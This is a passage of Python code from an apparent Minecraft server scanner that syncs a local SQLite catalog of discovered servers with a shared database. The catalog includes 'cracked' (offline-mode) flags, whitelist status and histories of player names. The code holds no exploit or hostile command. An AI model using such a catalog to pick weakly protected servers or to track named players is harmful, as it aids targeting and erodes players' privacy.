    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            try:
                ids = list(dict.fromkeys(str(ip) for ip in ip_ports if ip))
                for i in range(0, len(ids), 500):
                    chunk = ids[i:i + 500]
                    con.execute(
                        "UPDATE server_state SET needs_sync=0"
                        " WHERE needs_sync=1"
                        " AND COALESCE((SELECT MAX(seen_at)"
                        "  FROM server_history h"
                        "  WHERE h.server_id=(SELECT server_id"
                        "   FROM server_ids WHERE ip_port=server_state.ip_port)), 0) <= ?"
                        " AND ip_port IN (%s)"
                        % ",".join("?" * len(chunk)),
                        (watermark, *chunk))
                con.commit()
            except Exception:
                pass
        finally:
            con.close()


def netdb_collect_history_dirty(history_limit=NETDB_MAX_HISTORY_UPLOAD,
                                player_limit=NETDB_MAX_PLAYER_UPLOAD):
    """Local history rows that have not been uploaded to the shared DB."""
    _ensure_server_db()
    import sqlite3
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            con.row_factory = sqlite3.Row
            history = [dict(r) for r in con.execute(
                "SELECT i.ip_port, h.seen_at, h.players_online,"
                " h.max_players, h.players"
                " FROM server_history h"
                " JOIN server_ids i ON i.server_id=h.server_id"
                " JOIN server_history_unsynced u"
                "   ON u.server_id=h.server_id AND u.seen_at=h.seen_at"
                " ORDER BY h.seen_at ASC, i.ip_port ASC LIMIT ?",
                (max(1, int(history_limit)),))]
            # Format 4 carries the roster on the history row; the separate
            # player-event stream is kept for wire compatibility only.
            return history, []
        finally:
            con.close()


def netdb_mark_history_synced(history_rows, player_rows):
    """Mark successfully uploaded history rows so they are not sent again."""
    if not history_rows and not player_rows:
        return
    _ensure_server_db()
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            if history_rows:
                con.executemany(
                    "DELETE FROM server_history_unsynced"
                    " WHERE server_id=(SELECT server_id FROM server_ids"
                    "  WHERE ip_port=?) AND seen_at=?",
                    [(r["ip_port"], r["seen_at"]) for r in history_rows])
            con.commit()
        finally:
            con.close()


def netdb_merge_history(history_rows, player_rows):
    """Store downloaded history as already-synced local rows."""
    if not history_rows and not player_rows:
        return 0, 0
    _ensure_server_db()
    history_by_key = {}
    for raw in history_rows:
        if not isinstance(raw, dict):
            continue
        ip_port = strict_ip_port(raw.get("ip_port"))
        if not ip_port:
            continue
        try:
            seen_at = int(float(raw.get("seen_at", 0) or 0))
        except Exception:
            continue
        if seen_at <= 0:
            continue
        try:
            online = raw.get("players_online")
            online = None if online in (None, "") else max(0, int(online))
            maximum = raw.get("max_players")
            maximum = None if maximum in (None, "") else max(0, int(maximum))
        except Exception:
            online = maximum = None
        players = db_format.encode_player_blob(raw.get("players"))
        key = (ip_port, seen_at)
        existing = history_by_key.get(key)
        if existing is None:
            history_by_key[key] = [online, maximum, players]
        else:
            existing[2] = db_format.merge_player_blobs(existing[2], players)
    history_values = [(ip, seen, vals[0], vals[1], vals[2])
                      for (ip, seen), vals in history_by_key.items()]
    # Old servers still return player events separately from history rows.
    player_groups = {}
    for raw in player_rows:
        if not isinstance(raw, dict):
            continue
        ip_port = strict_ip_port(raw.get("ip_port"))
        name = str(raw.get("player_name", "") or "").strip()
        if not ip_port or not name:
            continue
        if (db_format.is_spoofed_player_name(name)
                or db_format.is_anonymous_player_name(name)):
            continue
        try:
            seen_at = int(float(raw.get("seen_at", 0) or 0))
        except Exception:
            continue
        if seen_at > 0:
            player_groups.setdefault((ip_port, seen_at), []).append(name[:32])
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            id_cache = {}

            def sid(ip):
                if ip not in id_cache:
                    id_cache[ip] = db_format.ensure_server_id(con, ip)
                return id_cache[ip]

            if history_values:
                inserts = [
                    (sid(ip), seen, online, maximum, players)
                    for ip, seen, online, maximum, players in history_values]
                con.executemany(
                    "INSERT INTO server_history"
                    " (server_id, seen_at, players_online, max_players,"
                    " players) VALUES (?, ?, ?, ?, ?)"
                    " ON CONFLICT(server_id, seen_at) DO UPDATE SET"
                    " players=COALESCE(server_history.players,"
                    " excluded.players)", inserts)
            for (ip_port, seen_at), names in player_groups.items():
                server_id = sid(ip_port)
                if server_id is None:
                    continue
                row = con.execute(
                    "SELECT players FROM server_history"
                    " WHERE server_id=? AND seen_at=?",
                    (server_id, seen_at)).fetchone()
                merged = db_format.merge_player_blobs(
                    row[0] if row else None, names)
                if row is None:
                    con.execute(
                        "INSERT OR IGNORE INTO server_history"
                        " (server_id, seen_at, players_online, max_players,"
                        " players) VALUES (?, ?, NULL, NULL, ?)",
                        (server_id, seen_at, merged))
                elif merged != row[0]:
                    con.execute(
                        "UPDATE server_history SET players=?"
                        " WHERE server_id=? AND seen_at=?",
                        (merged, server_id, seen_at))
            con.commit()
        finally:
            con.close()
    return len(history_values), sum(len(v) for v in player_groups.values())


def netdb_sync_history(url, token, timeout=None, compress=False,
                       download=True):
    """Upload unsynced local history and optionally page in shared history.

    ``download=False`` is used by the continuous scanner: it only publishes
    its sightings.  No history response is requested or transferred, and the
    local cursors are left untouched for a later full sync.

    The shared server exposes a bounded change log, so this is incremental
    while the cursor is inside the log window.  When the server reports a
    reset (expired cursor or a different history epoch), the client installs
    a fresh snapshot instead of silently missing history.
    """
    url = (url or "").strip().rstrip("/")
    token = (token or "").strip()
    if not url or not token:
        raise ConnectionError("enter the shared-DB URL and token first")
    cfg = netdb_load_config()
    history_since = cfg.get("last_history_seq", 0) or 0
    history_epoch = cfg.get("last_history_epoch", "") or ""
    player_since = cfg.get("last_player_seq", 0) or 0
    summary = {
        "history_uploaded": 0,
        "history_downloaded": 0,
        "player_events_uploaded": 0,
        "player_events_downloaded": 0,
        "history_unsupported": False,
    }
    try:
        for _ in range(NETDB_MAX_ROUNDS):
            history_up, players_up = netdb_collect_history_dirty()
            if not download and not history_up and not players_up:
                break
            payload = {
                "history": history_up,
                "players": players_up,
                "history_since": history_since,
                "history_epoch": history_epoch,
                "player_since": player_since,
                "limit": NETDB_HISTORY_PAGE,
                "download": bool(download),
                "format": db_format.CURRENT_FORMAT,
            }
            resp = _netdb_request(url + "/api/history/sync", token,
                                  method="POST", payload=payload,
                                  timeout=timeout, compress=compress)
            if not isinstance(resp, dict) or not resp.get("has_history"):
                summary["history_unsupported"] = True
                break
            if download and resp.get("reset"):
                # Do not mark this round's uploads synced: the snapshot may
                # have been produced before they committed.  Keeping them in
                # the local queue lets the previous-DB merge preserve any row
                # the snapshot missed.
                summary["history_uploaded"] += len(history_up)
                summary["player_events_uploaded"] += len(players_up)
                summary["history_reset"] = True
                try:
                    netdb_download_file(url, token, timeout=timeout)
                except NetdbDirectDownloadUnsupported:
                    rows, max_seq, now = netdb_download_all(
                        url, token, timeout=timeout)
                    netdb_replace_all(rows)
                    netdb_save_config(url, token, now, max_seq)
                return summary
            netdb_mark_history_synced(history_up, players_up)
            history_down = []
            players_down = []
            if download:
                history_down = [r for r in (resp.get("history") or [])
                                if isinstance(r, dict)]
                players_down = [r for r in (resp.get("players") or [])
                                if isinstance(r, dict)]
                netdb_merge_history(history_down, players_down)
                try:
                    history_since = max(history_since,
                                        int(resp.get("history_seq", 0) or 0))
                except Exception:
                    pass
                try:
                    history_epoch = str(resp.get("history_epoch")
                                        or history_epoch)
                except Exception:
                    pass
                try:
                    player_since = max(player_since,
                                       int(resp.get("player_seq", 0) or 0))
                except Exception:
                    pass
                netdb_save_config(last_history_seq=history_since,
                                  last_history_epoch=history_epoch,
                                  last_player_seq=player_since)
            summary["history_uploaded"] += len(history_up)
            summary["player_events_uploaded"] += len(players_up)
            summary["history_downloaded"] += len(history_down)
            summary["player_events_downloaded"] += len(players_down)
            if download:
                if (not history_up and not players_up
                        and len(history_down) < NETDB_HISTORY_PAGE
                        and len(players_down) < NETDB_HISTORY_PAGE):
                    break
            elif (len(history_up) < NETDB_MAX_HISTORY_UPLOAD
                  and len(players_up) < NETDB_MAX_PLAYER_UPLOAD):
                break
    except NetdbEndpointUnsupported:
        summary["history_unsupported"] = True
    return summary


def netdb_merge_remote(servers, upload_watermark=None):
    """Merge downloaded rows into the local DB. Returns (inserted, updated).

    Merged-in rows are already on the server so they arrive clean
    (needs_sync=0) -- unless the row changed locally mid-sync
    (last_seen past the upload watermark), in which case it stays dirty,
    or no upload ran at all, in which case a pre-existing dirty flag is
    preserved rather than wiped.
    """
    _ensure_server_db()
    if not servers:
        return 0, 0
    inserted = updated = 0
    no_upload = upload_watermark is None
    try:
        upload_watermark = float(upload_watermark or 0)
    except Exception:
        upload_watermark = 0.0
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            for raw in servers:
                if not isinstance(raw, dict):
                    continue
                ip_port = strict_ip_port(raw.get("ip_port"))
                if not ip_port:
                    continue
                # Never import bogons (loopback/LAN): other clients' local
                # test servers are meaningless here (and we never upload
                # our own, so skipping keeps both sides clean).
                try:
                    if _is_bogon_ip(get_ip_only(ip_port)):
                        continue
                except Exception:
                    pass
                try:
                    host, port = split_host_port(ip_port)
                except Exception:
                    host, port = ip_port, 25565
                r_first = float(raw.get("first_seen", 0) or 0)
                r_last = float(raw.get("last_seen", 0) or 0)
                try:
                    r_times = int(raw.get("times_seen", 1) or 1)
                except Exception:
                    r_times = 1
                r_online = int(raw.get("players_online", 0) or 0)
                r_maximum = int(raw.get("max_players", 0) or 0)
                has_remote_now = "players_now" in raw
                r_now = _decode_player_list(raw.get("players_now"))
                r_ever = _decode_player_list(raw.get("players_ever"))
                cur = con.execute("SELECT motd, players_online, max_players, version,"
                                  " protocol, cracked, whitelist, first_seen, last_seen,"
                                  " times_seen, last_source, needs_sync, players_now,"
                                  " players_ever, online FROM servers WHERE ip_port=?",
                                  (ip_port,))
                old = cur.fetchone()
                if old is None:
                    cur = con.execute(
                        "INSERT OR IGNORE INTO server_state (ip_port, host, port,"
                        " motd, players_online, max_players, version, protocol,"
                        " cracked, whitelist, times_seen, last_source,"
                        " needs_sync, players_now, players_ever, online)"
                        " VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 0, ?, ?, ?)",
                        (ip_port, None, port,
                         sanitize_motd(raw.get("motd", "")),
                         r_online, r_maximum,
                         sanitize_motd(raw.get("version", "") or ""),
                         raw.get("protocol"),
                         (db_format.cracked_state(raw.get("cracked"))
                          if db_format.source_is_cracked_verdict(
                              raw.get("last_source")) else None),
                         str(raw.get("whitelist", "") or ""),
                         max(1, r_times),
                         str(raw.get("last_source", "") or "netdb"),
                         _encode_player_list(r_now),
                         _encode_player_list(r_ever),
                         1 if raw.get("online", 1) else 0))
                    db_format.insert_range(
                        con, ip_port, r_first, r_last, r_online, r_maximum,
                        r_now, (), synced=1)
                    db_format.set_first_seen(
                        con, ip_port, r_first or r_last, replace=True)
                    if cur.rowcount:
                        inserted += 1
                    else:
                        # Appeared locally mid-sync (concurrent rescan won the
                        # race): keep it dirty so its sighting uploads next.
                        con.execute(
                            "UPDATE server_state SET needs_sync=1"
                            " WHERE ip_port=?", (ip_port,))
                        updated += 1
                    continue
                (o_motd, o_on, o_max, o_ver, o_proto, o_cracked, o_wl,
                 o_first, o_last, o_times, o_src, o_dirty, o_now, o_ever,
                 o_online) = old
                try:
                    o_first = float(o_first or 0)
                except Exception:
                    o_first = 0.0
                try:
                    o_last = float(o_last or 0)
                except Exception:
                    o_last = 0.0
                try:
                    o_times = int(o_times or 1)
                except Exception:
                    o_times = 1
                remote_newer = r_last > o_last
                if remote_newer:
                    motd = sanitize_motd(raw.get("motd", ""))
                    online = int(raw.get("players_online", 0) or 0)
                    maximum = int(raw.get("max_players", 0) or 0)
                    version = sanitize_motd(raw.get("version", "") or "")
                    protocol = raw.get("protocol")
                    src = str(raw.get("last_source", "") or "netdb")
                else:
                    motd, online, maximum = o_motd, o_on, o_max
                    version, protocol = o_ver, o_proto
                    src = o_src
                try:
                    old_online_flag = (1 if o_online is None
                                       else (0 if int(o_online) == 0 else 1))
                except Exception:
                    old_online_flag = 1
                remote_online_flag = 1 if raw.get("online", 1) else 0
                reset_first_seen = (
                    remote_newer and old_online_flag == 0
                    and remote_online_flag == 1 and bool(motd)
                    and str(o_motd or "") != str(motd or ""))
                if reset_first_seen:
                    # Prefer the reset time a current client sent; an old
                    # client only has the return sighting's last_seen.
                    first_seen = (r_first if r_first > o_first
                                  else max(o_first, r_last))
                elif o_first > 0 and r_first > 0:
                    first_seen = min(o_first, r_first)
                else:
                    first_seen = o_first or r_first
                remote_cracked = db_format.cracked_state(raw.get("cracked"))
                remote_authoritative = db_format.source_is_cracked_verdict(
                    raw.get("last_source"))
                if remote_authoritative and remote_newer:
                    cracked = remote_cracked
                else:
                    # Existing rows only change via an explicit check;
                    # preserve 0, 1, and the unset/NULL state.
                    cracked = o_cracked
                if (db_format.source_is_cracked_verdict(o_src)
                        and not db_format.source_is_cracked_verdict(src)):
                    src = o_src
                if remote_newer and raw.get("whitelist"):
                    whitelist = str(raw.get("whitelist"))
                else:
                    whitelist = o_wl or str(raw.get("whitelist", "") or "")
                times_seen = max(o_times, r_times) + (1 if remote_newer else 0)
                if "online" in raw:
                    online_state = 1 if raw.get("online") else 0
                else:
                    # A format-5 server does not send the flag yet; keep the
                    # local verdict instead of flipping every row online.
                    try:
                        online_state = (1 if o_online is None
                                        else (0 if int(o_online) == 0 else 1))
                    except Exception:
                        online_state = 1
                # An offline row has no live players, even when its last
                # successful timestamp is older than the local one.
                if online_state == 0:
                    online = 0
                # Player lists: current roster follows the newer sighting; if
                # the caller skipped downloading names, keep the local roster.
                if online_state == 0:
                    now_names = []
                elif remote_newer and has_remote_now:
                    now_names = r_now
                else:
                    now_names = _decode_player_list(o_now)
                ever_names = _merge_player_lists(
                    _merge_player_lists(o_ever, o_now), _merge_player_lists(r_ever, r_now))
                # Keep the row dirty if it changed locally after we collected
                # the upload batch (its new sighting still needs uploading).
                # With no upload phase, preserve whatever flag is there.
                if no_upload:
                    try:
                        still_dirty = 1 if int(o_dirty or 0) else 0
                    except Exception:
                        still_dirty = 0
                else:
                    still_dirty = 1 if o_last > upload_watermark else 0
                con.execute(
                    "UPDATE server_state SET host=?, port=?, motd=?,"
                    " players_online=?, max_players=?, version=?,"
                    " protocol=COALESCE(?, protocol), cracked=?, whitelist=?,"
                    " times_seen=?, last_source=?, needs_sync=?,"
                    " players_now=?, players_ever=?, online=? WHERE ip_port=?",
                    (None, port, motd, online, maximum, version, protocol,
                     cracked, whitelist, times_seen, src, still_dirty,
                     _encode_player_list(now_names),
                     _encode_player_list(ever_names), online_state, ip_port))
                db_format.insert_range(
                    con, ip_port, r_first, r_last, r_online, r_maximum,
                    r_now, (), synced=1)
                db_format.set_first_seen(
                    con, ip_port, first_seen or r_first or r_last,
                    replace=True)
                updated += 1
            con.commit()
        finally:
            con.close()
    _notify_server_db_tab()
    return inserted, updated


def netdb_get_credentials():
    """(url, token) for auto-sync: live Servers-tab fields first, else file.

    Returns ("", "") when the user never entered anything anywhere.
    """
    url = token = ""
    try:
        tab = _SERVER_DB_TAB_INSTANCE
        if tab is not None:
            try:
                url = (tab.netdb_url_edit.text() or "").strip()
            except Exception:
                pass
            try:
                token = (tab.netdb_token_edit.text() or "").strip()
            except Exception:
                pass
    except Exception:
        pass
    if url and token:
        return url.rstrip("/"), token
    try:
        cfg = netdb_load_config()
        return cfg.get("url", ""), cfg.get("token", "")
    except Exception:
        return "", ""


def _netdb_server_format(url, token, timeout=None):
    """Return the shared server's DB format, rejecting outdated servers."""
    global NETDB_SERVER_COMPRESSED_REQUESTS
    health = _netdb_request(url.rstrip("/") + "/api/health", token,
                            method="GET", timeout=timeout)
    try:
        fmt = int(health.get("format", 0) or 0)
    except Exception:
        fmt = 0
    if fmt < db_format.CURRENT_FORMAT:
        raise ConnectionError(
            f"shared DB format {db_format.CURRENT_FORMAT} required; "
            "update the server before syncing")
    NETDB_SERVER_COMPRESSED_REQUESTS = bool(
        health.get("compressed_requests"))
    return fmt


def netdb_download_all(url, token, timeout=None):
    """Download every server row from the shared DB using the seq cursor."""
    url = (url or "").strip().rstrip("/")
    token = (token or "").strip()
    if not url or not token:
        raise ConnectionError("enter the shared-DB URL and token first")
    cursor_seq = 0
    rows = {}
    max_seq = 0
    now = time.time()
    for _ in range(NETDB_MAX_ROUNDS):
        resp = _netdb_request(
            url + "/api/sync", token, method="POST",
            payload={"servers": [], "since": 0, "since_seq": cursor_seq,
                     "limit": NETDB_SERVER_PAGE,
                     "format": db_format.CURRENT_FORMAT},
            timeout=timeout)
        if not isinstance(resp, dict) or not resp.get("has_seq"):
            raise ConnectionError(
                "server does not support seq-based full downloads")
        try:
            now = float(resp.get("now", now) or now)
        except Exception:
            pass
        batch = [db_format.normalize_row(r)
                 for r in (resp.get("servers") or [])
                 if isinstance(r, dict)]
        if not batch:
            break
        top_seq = cursor_seq
        for r in batch:
            try:
                seq = int(r.get("seq", 0) or 0)
            except Exception:
                seq = 0
            if seq > top_seq:
                top_seq = seq
            if seq > max_seq:
                max_seq = seq
            ip = str(r.get("ip_port", "") or "")
            if ip:
                rows[ip] = r
        if top_seq <= cursor_seq:
            break
        cursor_seq = top_seq
        if len(batch) < NETDB_PAGE_SIZE:
            break
    return list(rows.values()), max_seq, now


def netdb_local_db_ready():
    """True when the local DB exists and has at least one server row."""
    import sqlite3
    try:
        if (not os.path.exists(SERVERS_DB_FILE)
                or os.path.getsize(SERVERS_DB_FILE) == 0):
            return False
        con = sqlite3.connect(SERVERS_DB_FILE, timeout=2)
        try:
            if not con.execute(
                    "SELECT 1 FROM sqlite_master"
                    " WHERE type IN ('table','view') AND name='servers'"
                    ).fetchone():
                return False
            return con.execute("SELECT 1 FROM servers LIMIT 1").fetchone() is not None
        finally:
            con.close()
    except Exception:
        return False


def _merge_previous_history(con):
    """Carry local sighting history across a direct DB-file replacement.

    A downloaded DB may carry only the shared server's aggregated sighting
    endpoints; copy the previous local rows for servers that still exist so
    the local graph keeps its per-sighting detail.
    """
    try:
        local = os.path.abspath(SERVERS_DB_FILE)
        current_row = con.execute("PRAGMA database_list").fetchone()
        current = os.path.abspath(current_row[2] or "") if current_row else ""
    except Exception:
        return
    if not local or current == local or not os.path.isfile(local):
        return
    try:
        con.execute("ATTACH DATABASE ? AS previous", (local,))
    except Exception:
        return
    try:
        found = con.execute(
            "SELECT 1 FROM previous.sqlite_master"
            " WHERE type='table' AND name='server_history'").fetchone()
        if found:
            try:
                prev_cols = {str(row[1]) for row in con.execute(
                    "PRAGMA previous.table_info(server_history)")}
            except Exception:
                prev_cols = set()
            has_players = "players" in prev_cols
            has_synced = "synced" in prev_cols
            has_unsynced = con.execute(
                "SELECT 1 FROM previous.sqlite_master"
                " WHERE type='table' AND name='server_history_unsynced'"
            ).fetchone() is not None
            has_server_id = "server_id" in prev_cols
            has_ids_table = con.execute(
                "SELECT 1 FROM previous.sqlite_master"
                " WHERE type='table' AND name='server_ids'").fetchone()
            if has_server_id and not has_ids_table:
                return
            join = (" JOIN previous.server_ids i"
                    " ON i.server_id=h.server_id") if has_server_id else ""
            queue_join = ""
            where = ""
            if has_synced:
                where = " WHERE h.synced=0"
            elif has_unsynced:
                queue_join = (" JOIN previous.server_history_unsynced u"
                              " ON u.server_id=h.server_id"
                              " AND u.seen_at=h.seen_at")
            else:
                return
            ip_expr = "i.ip_port" if has_server_id else "h.ip_port"
            select = [
                f"{ip_expr} AS ip_port",
                "CAST(h.seen_at AS INTEGER)",
                "h.players_online", "h.max_players",
                "h.players" if has_players else "NULL",
            ]
            try:
                main_ips = {str(r[0]) for r in con.execute(
                    "SELECT ip_port FROM main.server_state")}
            except Exception:
                main_ips = set()
            for ip_port, seen_at, online, maximum, players in con.execute(
                    f"SELECT {', '.join(select)}"
                    f" FROM previous.server_history h{join}{queue_join}{where}"):
                if ip_port not in main_ips:
                    continue
                server_id = db_format.ensure_server_id(con, ip_port)
                if server_id is None:
                    continue
                cur = con.execute(
                    "INSERT OR IGNORE INTO main.server_history"
                    " (server_id, seen_at, players_online, max_players,"
                    " players) VALUES (?, ?, ?, ?, ?)",
                    (server_id, int(seen_at or 0), online, maximum, players))
                if cur.rowcount:
                    con.execute(
                        "INSERT OR IGNORE INTO main.server_history_unsynced"
                        " (server_id, seen_at) VALUES (?, ?)",
                        (server_id, int(seen_at or 0)))
    finally:
        try:
            con.execute("DETACH DATABASE previous")
        except Exception:
            pass


def _prepare_downloaded_db(path):
    """Turn a server-schema DB into a local scanner DB. Returns (rows, max_seq)."""
    import sqlite3
    con = sqlite3.connect(path, timeout=10)
    try:
        con.row_factory = sqlite3.Row
        # The download is a temporary file that will be atomically replaced.
        # Disable journaling/fsync and keep memory bounded on small nodes.
        cache_kb = 16384 if NETDB_LOW_MEMORY else 65536
        temp_store = "FILE" if NETDB_LOW_MEMORY else "MEMORY"
        for pragma in ("PRAGMA journal_mode=OFF",
                       "PRAGMA synchronous=OFF",
                       f"PRAGMA temp_store={temp_store}",
                       f"PRAGMA cache_size=-{cache_kb}"):
            try:
                con.execute(pragma)
            except Exception:
                pass
        db_format.ensure_format(con)
        # Everything in a downloaded DB already came from the shared server.
        con.execute("DELETE FROM server_history_unsynced")
        # The change log is a server-side sync cursor; a read-only client
        # never uses it and it only makes the local file larger.
        try:
            con.execute("DELETE FROM history_changes")
        except Exception:
            pass
        base = db_format.base_table(con)
        cols = {str(r[1]) for r in con.execute(f"PRAGMA table_info({base})")}
        if not cols:
            raise ConnectionError("downloaded database has no servers table")
        added_columns = False
        if "needs_sync" not in cols:
            con.execute(
                f"ALTER TABLE {base} ADD COLUMN needs_sync INTEGER DEFAULT 0")
            added_columns = True
        con.execute(f"UPDATE {base} SET needs_sync=0 WHERE needs_sync<>0")
        max_seq = 0
        if "seq" in cols:
            max_seq = int(con.execute(
                f"SELECT COALESCE(MAX(seq), 0) FROM {base}").fetchone()[0] or 0)
        con.execute(f"CREATE INDEX IF NOT EXISTS idx_server_state_version"
                    f" ON {base}(version)")
        _init_history_schema(con)
        _merge_previous_history(con)
        db_format.ensure_view(con, recreate=added_columns)
        dedupe_stats = db_format.deduplicate_ports(con, mark_dirty=False)
        con.commit()
        # Only compact when the deduper actually removed pages; a plain
        # snapshot is already compact, and a second VACUUM would be slow.
        if dedupe_stats.get("removed_state"):
            try:
                con.execute("VACUUM")
            except Exception:
                pass
        rows = int(con.execute(
            f"SELECT COUNT(*) FROM {base}").fetchone()[0] or 0)
        quick = con.execute("PRAGMA quick_check").fetchone()
        if quick and str(quick[0]).lower() != "ok":
            raise ConnectionError(
                f"downloaded database failed quick_check: {quick[0]}")
        return rows, max_seq
    finally:
        con.close()


def _prepare_notes_downloaded_db(path):
    """Turn a server-schema notes DB into the local notes DB. Returns (rows, max_seq)."""
    import sqlite3
    con = sqlite3.connect(path, timeout=10)
    try:
        con.execute(NOTES_SCHEMA)
        cols = {str(r[1]) for r in con.execute("PRAGMA table_info(notes)")}
        if "needs_sync" not in cols:
            con.execute(
                "ALTER TABLE notes ADD COLUMN needs_sync INTEGER DEFAULT 0")
        con.execute("UPDATE notes SET needs_sync=0")
        max_seq = 0
        if "seq" in cols:
            max_seq = int(con.execute(
                "SELECT COALESCE(MAX(seq), 0) FROM notes").fetchone()[0] or 0)
            try:
                con.execute("DROP INDEX IF EXISTS idx_notes_seq")
                con.execute("ALTER TABLE notes DROP COLUMN seq")
            except Exception:
                pass
        con.execute("CREATE INDEX IF NOT EXISTS idx_notes_ip "
                    "ON notes(ip_port)")
        con.execute("CREATE INDEX IF NOT EXISTS idx_notes_created "
                    "ON notes(created_at ASC)")
        con.commit()
        try:
            con.execute("VACUUM")
        except Exception:
            pass
        rows = int(con.execute(
            "SELECT COUNT(*) FROM notes").fetchone()[0] or 0)
        quick = con.execute("PRAGMA quick_check").fetchone()
        if quick and str(quick[0]).lower() != "ok":
            raise ConnectionError(
                f"downloaded notes DB failed quick_check: {quick[0]}")
        return rows, max_seq
    finally:
        con.close()


def _netdb_download_db(url, token, endpoint, target_file, prepare,
                       after_install, lock, progress=None, timeout=None):
    """Shared direct-SQLite download installer."""
    url = (url or "").strip().rstrip("/")
    token = (token or "").strip()
    if not url or not token:
        raise ConnectionError("enter the shared-DB URL and token first")
    timeout = timeout or NETDB_DOWNLOAD_TIMEOUT
    target = os.path.abspath(target_file)
    target_dir = os.path.dirname(target) or "."
    os.makedirs(target_dir, exist_ok=True)
    fd, tmp = tempfile.mkstemp(prefix=".db-download-", dir=target_dir)
    os.close(fd)
    now = time.time()
    try:
        parsed = urllib.parse.urlparse(url + endpoint)
        path = parsed.path or endpoint
        if parsed.query:
            path += "?" + parsed.query
        headers = {
            "User-Agent": "MC-Scanner",
            "Accept-Encoding": NETDB_ACCEPT_ENCODING,
            "X-DB-Format": str(db_format.CURRENT_FORMAT),
        }
        headers.update(_netdb_auth_headers("GET", path, b"", token))
        req = urllib.request.Request(url + endpoint, headers=headers,
                                     method="GET")
        total = 0
        done = 0
        history_seq_hdr = player_seq_hdr = None
        history_epoch_hdr = ""
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            try:
                history_seq_hdr = int(resp.headers.get("X-History-Seq"))
            except Exception:
                history_seq_hdr = None
            try:
                history_epoch_hdr = str(
                    resp.headers.get("X-History-Epoch") or "")
            except Exception:
                history_epoch_hdr = ""
            try:
                player_seq_hdr = int(resp.headers.get("X-Player-Seq"))
            except Exception:
                player_seq_hdr = None
            try:
                db_size_hdr = int(resp.headers.get("X-DB-Size") or 0)
            except Exception:
                db_size_hdr = 0
            if db_size_hdr:
                try:
                    free = shutil.disk_usage(target_dir).free
                    margin = 64 * 1024 * 1024
                    if free < db_size_hdr + margin:
                        raise ConnectionError(
                            "not enough free disk space for the downloaded "
                            f"database ({db_size_hdr / (1024 * 1024):.0f} MB "
                            f"needed, {free / (1024 * 1024):.0f} MB free)")
                except ConnectionError:
                    raise
                except OSError:
                    pass
            try:
                from email.utils import parsedate_to_datetime
                dt = parsedate_to_datetime(resp.headers.get("Date") or "")
                now = dt.timestamp()
            except Exception:
                pass
            try:
                total = int(resp.headers.get("Content-Length") or 0)
            except Exception:
                total = 0
            encoding = (resp.headers.get("Content-Encoding") or "").lower()
            if encoding == "zstd" and not _HAS_ZSTD:
                raise ConnectionError(
                    "server sent zstd but neither compression.zstd nor the zstd CLI is available")
            compressed = encoding in ("gzip", "zstd")
            with open(tmp, "wb") as f:
                if compressed:
                    # Decompress incrementally.  Buffering the whole snapshot
                    # (and its decompressed copy) OOMs 1 GB Raspberry Pis.
                    if encoding == "gzip":
                        dec = zlib.decompressobj(16 + zlib.MAX_WBITS)
                        while True:
                            chunk = resp.read(1024 * 1024)
                            if not chunk:
                                break
                            out = dec.decompress(chunk)
                            if out:
                                f.write(out)
                            done += len(chunk)
                            if progress is not None:
                                try:
                                    progress(done, total)
                                except Exception:
                                    pass
                        tail = dec.flush()
                        if tail:
                            f.write(tail)
                        if not dec.eof:
                            raise ConnectionError(
                                "compressed database download was truncated")
                    elif _zstd is not None:
                        dec = _zstd.ZstdDecompressor()
                        while True:
                            chunk = resp.read(1024 * 1024)
                            if not chunk:
                                break
                            out = dec.decompress(chunk)
                            if out:
                                f.write(out)
                            done += len(chunk)
                            if progress is not None:
                                try:
                                    progress(done, total)
                                except Exception:
                                    pass
                        if not dec.eof:
                            raise ConnectionError(
                                "compressed database download was truncated")
                    elif _ZSTD_CLI:
                        proc = subprocess.Popen(
                            [_ZSTD_CLI, "-d", "-q", "-c"],
                            stdin=subprocess.PIPE, stdout=f,
                            stderr=subprocess.PIPE)
                        try:
                            while True:
                                chunk = resp.read(1024 * 1024)
                                if not chunk:
                                    break
                                proc.stdin.write(chunk)
                                done += len(chunk)
                                if progress is not None:
                                    try:
                                        progress(done, total)
                                    except Exception:
                                        pass
                            proc.stdin.close()
                            stderr = proc.stderr.read()
                            code = proc.wait()
                        finally:
                            try:
                                proc.stdin.close()
                            except Exception:
                                pass
                        if code != 0:
                            raise ConnectionError(
                                "zstd database decompression failed: "
                                + stderr.decode("utf-8", errors="replace")[:200])
                    else:
                        raise ConnectionError(
                            "server sent zstd but no zstd decoder is available")
                else:
                    while True:
                        chunk = resp.read(1024 * 1024)
                        if not chunk:
                            break
                        f.write(chunk)
                        done += len(chunk)
                        if progress is not None:
                            try:
                                progress(done, total)
                            except Exception:
                                pass
        if total and done != total:
            raise ConnectionError("database download was truncated")
        prepared = prepare(tmp)
        with lock:
            for suffix in ("-wal", "-shm"):
                try:
                    os.unlink(target + suffix)
                except FileNotFoundError:
                    pass
            os.replace(tmp, target)
            tmp = None
        try:
            after_install()
        except Exception:
            pass
        if endpoint == "/api/db" and history_seq_hdr is not None:
            # The snapshot already contains all history up to this change
            # sequence.  Continue incremental history sync after it instead
            # of downloading the entire shared history again.
            try:
                netdb_save_config(
                    last_history_seq=history_seq_hdr,
                    last_history_epoch=history_epoch_hdr,
                    last_player_seq=(player_seq_hdr
                                     if player_seq_hdr is not None else 0))
            except Exception:
                pass
        _notify_server_db_tab()
        return (*prepared, now)
    except urllib.error.HTTPError as exc:
        if exc.code in (404, 405):
            raise NetdbDirectDownloadUnsupported(
                f"server does not expose {endpoint}") from exc
        if exc.code == 401:
            raise ConnectionError("rejected: wrong token?") from exc
        if exc.code == 429:
            raise ConnectionError(
                "throttled: too many failed logins, wait a minute") from exc
        try:
            detail = exc.read().decode("utf-8", errors="replace")[:200]
        except Exception:
            detail = ""
        raise ConnectionError(
            f"HTTP {exc.code}{(': ' + detail) if detail else ''}") from exc
    finally:
        if tmp:
            try:
                os.unlink(tmp)
            except OSError:
                pass


def netdb_download_file(url, token, progress=None, timeout=None):
    """Download the server's SQLite DB directly, install it, return (rows, seq, now)."""
    return _netdb_download_db(
        url, token, "/api/db", SERVERS_DB_FILE, _prepare_downloaded_db,
        init_server_db, _SERVER_DB_LOCK, progress=progress, timeout=timeout)


